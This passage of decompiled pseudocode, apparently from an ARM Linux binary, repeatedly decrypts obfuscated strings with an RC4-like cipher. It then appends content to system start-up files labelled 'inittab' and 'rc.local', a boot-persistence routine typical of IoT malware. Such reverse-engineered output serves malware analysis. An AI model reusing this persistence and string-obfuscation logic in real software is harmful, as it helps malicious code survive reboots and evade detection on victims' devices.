        bVar20 = iVar8 == iVar12;
      }
      FUN_00062d9c(iVar17);
    }
  }
  FUN_0004a83c(puVar5,"inittab",bVar20);
  iVar17 = DAT_000867ec;
  if (*(char *)(DAT_000867ec + 0x1a6) != '\0') {
    FUN_00039a00(local_1258);
    pbVar23 = *(byte **)(iVar17 + 0x1a0);
    uVar25 = (uint)*(ushort *)(iVar17 + 0x1a4);
    FUN_00036ed0(abStack_238,local_1258,0x100);
    if (uVar25 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar3 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = abStack_238[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_238[sVar1];
        abStack_238[iVar12] = abStack_238[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_238[bVar13] = bVar19;
        uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar3) {
          uVar4 = uVar3 >> 0x1f | uVar3 << 1;
        }
        uVar25 = uVar25 - 1;
        uVar3 = abStack_238
                [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar4;
        uVar10 = uVar3 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
        uVar3 = uVar4;
        pbVar23 = pbVar23 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1a6) = 0;
  }
  pbVar23 = *(byte **)(iVar17 + 0x1a0);
  FUN_00039a00(local_1258);
  uVar25 = (uint)*(ushort *)(iVar17 + 0x1a4);
  FUN_00036ed0(abStack_238,local_1258,0x100);
  if (uVar25 != 0) {
    iVar12 = 0;
    bVar13 = 0;
    cVar16 = '\0';
    pbVar24 = pbVar23;
    uVar3 = 1;
    do {
      iVar12 = (iVar12 + 1) % 0x100;
      bVar19 = abStack_238[iVar12];
      bVar13 = bVar19 + bVar13;
      sVar1 = (short)iVar12 + (ushort)bVar13;
      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
      bVar2 = abStack_238[sVar1];
      abStack_238[iVar12] = abStack_238[bVar13];
      cVar16 = bVar2 + cVar16;
      abStack_238[bVar13] = bVar19;
      uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
      if (-1 < (int)uVar3) {
        uVar4 = uVar3 >> 0x1f | uVar3 << 1;
      }
      uVar25 = uVar25 - 1;
      uVar3 = abStack_238
              [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^ uVar4
      ;
      uVar10 = uVar3 & 0xff;
      *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
      pbVar24 = pbVar24 + 1;
      uVar3 = uVar4;
    } while (uVar25 != 0);
  }
  bVar20 = true;
  *(undefined1 *)(iVar17 + 0x1a6) = 1;
  iVar17 = FUN_0004a794(pbVar23,local_22f0);
  if (iVar17 != 0) goto LAB_000497cc;
  iVar12 = FUN_0005dd84(pbVar23,auStack_12f0);
  iVar17 = DAT_000867ec;
  uVar25 = local_12e0 & 0xfff;
  if (iVar12 != 0) {
    uVar25 = 0x1ed;
  }
  if (*(char *)(DAT_000867ec + 0x1d6) != '\0') {
    FUN_00039a00(local_1258);
    pbVar24 = *(byte **)(iVar17 + 0x1d0);
    uVar3 = (uint)*(ushort *)(iVar17 + 0x1d4);
    FUN_00036ed0(abStack_238,local_1258,0x100);
    if (uVar3 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar4 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = abStack_238[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_238[sVar1];
        abStack_238[iVar12] = abStack_238[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_238[bVar13] = bVar19;
        uVar10 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar10 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar3 = uVar3 - 1;
        uVar4 = abStack_238
                [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar10;
        uVar21 = uVar4 & 0xff;
        *pbVar24 = *pbVar24 ^ (byte)(uVar21 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar21 >> 5));
        uVar4 = uVar10;
        pbVar24 = pbVar24 + 1;
      } while (uVar3 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1d6) = 0;
  }
  FUN_0005e098(local_1258,0x1020,*(undefined4 *)(iVar17 + 0x1d0),local_22f0);
  iVar17 = DAT_000867ec;
  if (*(char *)(DAT_000867ec + 0x1d6) == '\0') {
    FUN_00039a00(abStack_238);
    pbVar24 = *(byte **)(iVar17 + 0x1d0);
    uVar3 = (uint)*(ushort *)(iVar17 + 0x1d4);
    FUN_00036ed0(abStack_128,abStack_238,0x100);
    if (uVar3 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar4 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = abStack_128[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_128[sVar1];
        abStack_128[iVar12] = abStack_128[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_128[bVar13] = bVar19;
        uVar10 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar10 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar3 = uVar3 - 1;
        uVar4 = abStack_128
                [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                uVar10;
        uVar21 = uVar4 & 0xff;
        *pbVar24 = *pbVar24 ^ (byte)(uVar21 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar21 >> 5));
        uVar4 = uVar10;
        pbVar24 = pbVar24 + 1;
      } while (uVar3 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1d6) = 1;
  }
  bVar20 = false;
  iVar17 = FUN_0005a914(pbVar23,0);
  if (iVar17 == -1) {
LAB_00049768:
    iVar17 = FUN_0005a914(pbVar23,0x441,0x1a4);
    if (iVar17 != -1) {
LAB_00049780:
      iVar12 = FUN_000617fc(local_1258);
      if (iVar12 == 0) {
        bVar20 = true;
      }
      else {
        iVar8 = FUN_00063100(iVar17,local_1258,iVar12);
        bVar20 = iVar8 == iVar12;
      }
      FUN_00062d9c(iVar17);
    }
  }
  else {
    iVar12 = thunk_FUN_0005b8cc(0x2001);
    if (iVar12 == 0) {
      FUN_00062d9c(iVar17);
      goto LAB_00049768;
    }
    iVar8 = FUN_00062fdc(iVar17,iVar12,0x2000);
    FUN_00062d9c(iVar17);
    if (iVar8 == -1 || iVar8 + 1 < 0 != SCARRY4(iVar8,1)) {
      thunk_FUN_0005ae1c(iVar12);
      goto LAB_00049768;
    }
    *(undefined1 *)(iVar12 + iVar8) = 0;
    iVar17 = DAT_000867ec;
    if (*(char *)(DAT_000867ec + 0x1e6) != '\0') {
      FUN_00039a00(abStack_238);
      pbVar24 = *(byte **)(iVar17 + 0x1e0);
      uVar3 = (uint)*(ushort *)(iVar17 + 0x1e4);
      FUN_00036ed0(abStack_128,abStack_238,0x100);
      if (uVar3 != 0) {
        iVar9 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar4 = 1;
        do {
          iVar9 = (iVar9 + 1) % 0x100;
          bVar19 = abStack_128[iVar9];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar9 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_128[sVar1];
          abStack_128[iVar9] = abStack_128[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_128[bVar13] = bVar19;
          uVar10 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar4) {
            uVar10 = uVar4 >> 0x1f | uVar4 << 1;
          }
          uVar3 = uVar3 - 1;
          uVar4 = abStack_128
                  [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                  uVar10;
          uVar21 = uVar4 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar21 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar21 >> 5));
          uVar4 = uVar10;
          pbVar24 = pbVar24 + 1;
        } while (uVar3 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1e6) = 0;
    }
    pbVar24 = *(byte **)(iVar17 + 0x1e0);
    iVar9 = FUN_00061d14(iVar12,pbVar24);
    FUN_00039a00(abStack_238);
    uVar3 = (uint)*(ushort *)(iVar17 + 0x1e4);
    FUN_00036ed0(abStack_128,abStack_238,0x100);
    if (uVar3 != 0) {
      iVar11 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar4 = 1;
      do {
        iVar11 = (iVar11 + 1) % 0x100;
        bVar19 = abStack_128[iVar11];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar11 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_128[sVar1];
        abStack_128[iVar11] = abStack_128[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_128[bVar13] = bVar19;
        uVar10 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar10 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar10;
        uVar3 = uVar3 - 1;
        uVar10 = abStack_128
                 [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                 uVar4;
        uVar21 = uVar10 & 0xff;
        *pbVar24 = *pbVar24 ^ (byte)(uVar21 >> 4) ^ ((byte)(uVar10 << 3) | (byte)(uVar21 >> 5));
        pbVar24 = pbVar24 + 1;
      } while (uVar3 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1e6) = 1;
    if (iVar9 == 0) {
      thunk_FUN_0005ae1c(iVar12);
      iVar17 = FUN_0005a914(pbVar23,0x441,0x1a4);
      if (iVar17 == -1) {
        bVar20 = false;
        goto LAB_000497cc;
      }
      goto LAB_00049780;
    }
    iVar17 = FUN_000617fc(local_1258);
    iVar11 = thunk_FUN_0005b8cc(iVar17 + iVar8);
    if (iVar11 == 0) {
      thunk_FUN_0005ae1c(iVar12);
      bVar20 = false;
    }
    else {
      iVar18 = iVar9 - iVar12;
      FUN_00036ed0(iVar11,iVar12,iVar18);
      FUN_00036ed0(iVar11 + iVar18,local_1258,iVar17);
      FUN_00036ed0(iVar11 + iVar18 + iVar17,iVar9,iVar8 - iVar18);
      thunk_FUN_0005ae1c(iVar12);
      iVar17 = FUN_0005a914(pbVar23,0x241,uVar25);
      if (iVar17 == -1) {
        bVar20 = false;
      }
      else {
        iVar12 = FUN_000617fc(iVar11);
        if (iVar12 == 0) {
          bVar20 = true;
        }
        else {
          iVar8 = FUN_00063100(iVar17,iVar11,iVar12);
          bVar20 = iVar8 == iVar12;
        }
        FUN_00062d9c(iVar17);
      }
      thunk_FUN_0005ae1c(iVar11);
    }
  }
LAB_000497cc:
  FUN_0004a83c(puVar5,"rc.local",bVar20);
  iVar17 = DAT_000867ec;
  if (*(char *)(DAT_000867ec + 0x1b6) != '\0') {
    FUN_00039a00(local_1258);
    pbVar23 = *(byte **)(iVar17 + 0x1b0);
    uVar25 = (uint)*(ushort *)(iVar17 + 0x1b4);
    FUN_00036ed0(abStack_238,local_1258,0x100);
    if (uVar25 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar3 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = abStack_238[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_238[sVar1];
        abStack_238[iVar12] = abStack_238[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_238[bVar13] = bVar19;
        uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar3) {
          uVar4 = uVar3 >> 0x1f | uVar3 << 1;
        }
        uVar25 = uVar25 - 1;
        uVar3 = abStack_238
                [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar4;
        uVar10 = uVar3 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
        uVar3 = uVar4;
        pbVar23 = pbVar23 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1b6) = 0;
  }
  pbVar23 = *(byte **)(iVar17 + 0x1b0);
  FUN_00039a00(local_1258);
  uVar25 = (uint)*(ushort *)(iVar17 + 0x1b4);
  FUN_00036ed0(abStack_238,local_1258,0x100);
  if (uVar25 != 0) {
    iVar12 = 0;
    bVar13 = 0;
    cVar16 = '\0';
    pbVar24 = pbVar23;
    uVar3 = 1;
    do {
      iVar12 = (iVar12 + 1) % 0x100;
      bVar19 = abStack_238[iVar12];
      bVar13 = bVar19 + bVar13;
      sVar1 = (short)iVar12 + (ushort)bVar13;
      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
      bVar2 = abStack_238[sVar1];
      abStack_238[iVar12] = abStack_238[bVar13];
      cVar16 = bVar2 + cVar16;
      abStack_238[bVar13] = bVar19;
      uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
      if (-1 < (int)uVar3) {
        uVar4 = uVar3 >> 0x1f | uVar3 << 1;
      }
      uVar25 = uVar25 - 1;
      uVar3 = abStack_238
              [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^ uVar4
      ;
      uVar10 = uVar3 & 0xff;
      *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
      pbVar24 = pbVar24 + 1;
      uVar3 = uVar4;
    } while (uVar25 != 0);
  }
  bVar20 = true;
  *(undefined1 *)(iVar17 + 0x1b6) = 1;
  iVar12 = FUN_0004a794(pbVar23,local_22f0);
  iVar17 = DAT_000867ec;
  if (iVar12 == 0) {
    if (*(char *)(DAT_000867ec + 0x1d6) != '\0') {
      FUN_00039a00(local_1258);
      pbVar24 = *(byte **)(iVar17 + 0x1d0);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1d4);
      FUN_00036ed0(abStack_238,local_1258,0x100);
      if (uVar25 != 0) {
        iVar12 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar12 = (iVar12 + 1) % 0x100;
          bVar19 = abStack_238[iVar12];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar12 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_238[sVar1];
          abStack_238[iVar12] = abStack_238[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_238[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar25 = uVar25 - 1;
          uVar3 = abStack_238
                  [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                  uVar4;
          uVar10 = uVar3 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar24 = pbVar24 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1d6) = 0;
    }
    FUN_0005e098(local_1258,0x1020,*(undefined4 *)(iVar17 + 0x1d0),local_22f0);
    iVar17 = DAT_000867ec;
    if (*(char *)(DAT_000867ec + 0x1d6) == '\0') {
      FUN_00039a00(abStack_238);
      pbVar24 = *(byte **)(iVar17 + 0x1d0);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1d4);
      FUN_00036ed0(abStack_128,abStack_238,0x100);
      if (uVar25 != 0) {
        iVar12 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar12 = (iVar12 + 1) % 0x100;
          bVar19 = abStack_128[iVar12];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar12 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_128[sVar1];
          abStack_128[iVar12] = abStack_128[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_128[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar25 = uVar25 - 1;
          uVar3 = abStack_128
                  [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                  uVar4;
          uVar10 = uVar3 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar24 = pbVar24 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1d6) = 1;
    }
    iVar17 = FUN_0005a914(pbVar23,0x441,0x1a4);
    if (iVar17 == -1) {
      bVar20 = false;
    }
    else {
      iVar12 = FUN_000617fc(local_1258);
      if (iVar12 == 0) {
        bVar20 = true;
      }
      else {
        iVar8 = FUN_00063100(iVar17,local_1258,iVar12);
        bVar20 = iVar8 == iVar12;
      }
      FUN_00062d9c(iVar17);
    }
  }
  FUN_0004a83c(puVar5,&DAT_00013fb4,bVar20);
  iVar17 = DAT_000867ec;
  if (*(char *)(DAT_000867ec + 0x1be) != '\0') {
    FUN_00039a00(local_1258);
    pbVar23 = *(byte **)(iVar17 + 0x1b8);
    uVar25 = (uint)*(ushort *)(iVar17 + 0x1bc);
    FUN_00036ed0(abStack_238,local_1258,0x100);
    if (uVar25 != 0) {
      iVar12 = 0;
      bVar13 = 0;
      cVar16 = '\0';
      uVar3 = 1;
      do {
        iVar12 = (iVar12 + 1) % 0x100;
        bVar19 = abStack_238[iVar12];
        bVar13 = bVar19 + bVar13;
        sVar1 = (short)iVar12 + (ushort)bVar13;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar2 = abStack_238[sVar1];
        abStack_238[iVar12] = abStack_238[bVar13];
        cVar16 = bVar2 + cVar16;
        abStack_238[bVar13] = bVar19;
        uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar3) {
          uVar4 = uVar3 >> 0x1f | uVar3 << 1;
        }
        uVar25 = uVar25 - 1;
        uVar3 = abStack_238
                [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                uVar4;
        uVar10 = uVar3 & 0xff;
        *pbVar23 = *pbVar23 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
        uVar3 = uVar4;
        pbVar23 = pbVar23 + 1;
      } while (uVar25 != 0);
    }
    *(undefined1 *)(iVar17 + 0x1be) = 0;
  }
  pbVar23 = *(byte **)(iVar17 + 0x1b8);
  FUN_00039a00(local_1258);
  uVar25 = (uint)*(ushort *)(iVar17 + 0x1bc);
  FUN_00036ed0(abStack_238,local_1258,0x100);
  if (uVar25 != 0) {
    iVar12 = 0;
    bVar13 = 0;
    cVar16 = '\0';
    uVar3 = 1;
    pbVar24 = pbVar23;
    do {
      iVar12 = (iVar12 + 1) % 0x100;
      bVar19 = abStack_238[iVar12];
      bVar13 = bVar19 + bVar13;
      sVar1 = (short)iVar12 + (ushort)bVar13;
      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
      bVar2 = abStack_238[sVar1];
      abStack_238[iVar12] = abStack_238[bVar13];
      cVar16 = bVar2 + cVar16;
      abStack_238[bVar13] = bVar19;
      uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
      if (-1 < (int)uVar3) {
        uVar4 = uVar3 >> 0x1f | uVar3 << 1;
      }
      uVar3 = uVar4;
      uVar25 = uVar25 - 1;
      uVar4 = abStack_238
              [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^ uVar3
      ;
      uVar10 = uVar4 & 0xff;
      *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar10 >> 5));
      pbVar24 = pbVar24 + 1;
    } while (uVar25 != 0);
  }
  bVar20 = true;
  *(undefined1 *)(iVar17 + 0x1be) = 1;
  iVar17 = FUN_0004a794(pbVar23,local_22f0);
  if (iVar17 == 0) {
    iVar12 = FUN_00062d74(pbVar23,0);
    iVar17 = DAT_000867ec;
    if (*(char *)(DAT_000867ec + 0x1d6) != '\0') {
      FUN_00039a00(local_1258);
      pbVar24 = *(byte **)(iVar17 + 0x1d0);
      uVar25 = (uint)*(ushort *)(iVar17 + 0x1d4);
      FUN_00036ed0(abStack_238,local_1258,0x100);
      if (uVar25 != 0) {
        iVar8 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar8 = (iVar8 + 1) % 0x100;
          bVar19 = abStack_238[iVar8];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar8 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_238[sVar1];
          abStack_238[iVar8] = abStack_238[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_238[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar25 = uVar25 - 1;
          uVar3 = abStack_238
                  [(uint)abStack_238[(byte)(cVar16 + bVar13)] + (uint)abStack_238[sVar1] & 0xff] ^
                  uVar4;
          uVar10 = uVar3 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          pbVar24 = pbVar24 + 1;
          uVar3 = uVar4;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1d6) = 0;
    }
    FUN_0005e098(local_1258,0x1020,*(undefined4 *)(iVar17 + 0x1d0),local_22f0);
    iVar17 = DAT_000867ec;
    puVar22 = (ushort *)(DAT_000867ec + 0x1d4);
    if (*(char *)(DAT_000867ec + 0x1d6) == '\0') {
      FUN_00039a00(abStack_238);
      uVar25 = (uint)*puVar22;
      pbVar24 = *(byte **)(iVar17 + 0x1d0);
      FUN_00036ed0(abStack_128,abStack_238,0x100);
      if (uVar25 != 0) {
        iVar8 = 0;
        bVar13 = 0;
        cVar16 = '\0';
        uVar3 = 1;
        do {
          iVar8 = (iVar8 + 1) % 0x100;
          bVar19 = abStack_128[iVar8];
          bVar13 = bVar19 + bVar13;
          sVar1 = (short)iVar8 + (ushort)bVar13;
          sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
          bVar2 = abStack_128[sVar1];
          abStack_128[iVar8] = abStack_128[bVar13];
          cVar16 = bVar2 + cVar16;
          abStack_128[bVar13] = bVar19;
          uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar3) {
            uVar4 = uVar3 >> 0x1f | uVar3 << 1;
          }
          uVar25 = uVar25 - 1;
          uVar3 = abStack_128
                  [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                  uVar4;
          uVar10 = uVar3 & 0xff;
          *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5));
          uVar3 = uVar4;
          pbVar24 = pbVar24 + 1;
        } while (uVar25 != 0);
      }
      *(undefined1 *)(iVar17 + 0x1d6) = 1;
    }
    if (iVar12 == 0) {
      iVar17 = FUN_0005a914(pbVar23,0x441,0x1a4);
      if (iVar17 != -1) {
        iVar12 = FUN_000617fc(local_1258);
        if (iVar12 == 0) {
          bVar20 = true;
        }
        else {
          iVar8 = FUN_00063100(iVar17,local_1258,iVar12);
          bVar20 = iVar8 == iVar12;
        }
        FUN_00062d9c(iVar17);
        goto LAB_0004a6f0;
      }
    }
    else {
      if (*(char *)(iVar17 + 0x1de) != '\0') {
        FUN_00039a00(abStack_238);
        uVar25 = (uint)*(ushort *)(iVar17 + 0x1dc);
        pbVar24 = *(byte **)(iVar17 + 0x1d8);
        FUN_00036ed0(abStack_128,abStack_238,0x100);
        if (uVar25 != 0) {
          iVar12 = 0;
          bVar13 = 0;
          cVar16 = '\0';
          uVar3 = 1;
          do {
            iVar12 = (iVar12 + 1) % 0x100;
            bVar19 = abStack_128[iVar12];
            bVar13 = bVar19 + bVar13;
            sVar1 = (short)iVar12 + (ushort)bVar13;
            sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
            bVar2 = abStack_128[sVar1];
            abStack_128[iVar12] = abStack_128[bVar13];
            cVar16 = bVar2 + cVar16;
            abStack_128[bVar13] = bVar19;
            uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
            if (-1 < (int)uVar3) {
              uVar4 = uVar3 >> 0x1f | uVar3 << 1;
            }
            uVar3 = uVar4;
            uVar25 = uVar25 - 1;
            uVar4 = abStack_128
                    [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff] ^
                    uVar3;
            uVar10 = uVar4 & 0xff;
            *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar10 >> 5));
            pbVar24 = pbVar24 + 1;
          } while (uVar25 != 0);
        }
        *(undefined1 *)(iVar17 + 0x1de) = 0;
      }
      uVar15 = *(undefined4 *)(iVar17 + 0x1d8);
      iVar12 = FUN_000617fc(uVar15);
      iVar8 = FUN_000617fc(local_1258);
      iVar9 = thunk_FUN_0005b8cc(iVar8 + iVar12 + 1);
      iVar17 = DAT_000867ec;
      if (iVar9 != 0) {
        FUN_00036ed0(iVar9,uVar15,iVar12);
        FUN_00036ed0(iVar9 + iVar12,local_1258,iVar8);
        bVar20 = false;
        *(undefined1 *)(iVar9 + iVar8 + iVar12) = 0;
        iVar17 = DAT_000867ec;
        if (*(char *)(DAT_000867ec + 0x1de) == '\0') {
          FUN_00039a00(abStack_238);
          pbVar24 = *(byte **)(iVar17 + 0x1d8);
          uVar25 = (uint)*(ushort *)(iVar17 + 0x1dc);
          FUN_00036ed0(abStack_128,abStack_238,0x100);
          if (uVar25 != 0) {
            iVar12 = 0;
            bVar13 = 0;
            cVar16 = '\0';
            uVar3 = 1;
            do {
              iVar12 = (iVar12 + 1) % 0x100;
              bVar19 = abStack_128[iVar12];
              bVar13 = bVar19 + bVar13;
              sVar1 = (short)iVar12 + (ushort)bVar13;
              sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
              bVar2 = abStack_128[sVar1];
              abStack_128[iVar12] = abStack_128[bVar13];
              cVar16 = bVar2 + cVar16;
              abStack_128[bVar13] = bVar19;
              uVar4 = (uVar3 >> 0x1f | uVar3 << 1) ^ 0xd800a4;
              if (-1 < (int)uVar3) {
                uVar4 = uVar3 >> 0x1f | uVar3 << 1;
              }
              uVar25 = uVar25 - 1;
              uVar3 = abStack_128
                      [(uint)abStack_128[(byte)(cVar16 + bVar13)] + (uint)abStack_128[sVar1] & 0xff]
                      ^ uVar4;
              uVar10 = uVar3 & 0xff;
              *pbVar24 = *pbVar24 ^ (byte)(uVar10 >> 4) ^ ((byte)(uVar3 << 3) | (byte)(uVar10 >> 5))
              ;
              pbVar24 = pbVar24 + 1;
              uVar3 = uVar4;
            } while (uVar25 != 0);
          }
          *(undefined1 *)(iVar17 + 0x1de) = 1;
        }
        iVar17 = FUN_0005a914(pbVar23,0x441,0x1a4);
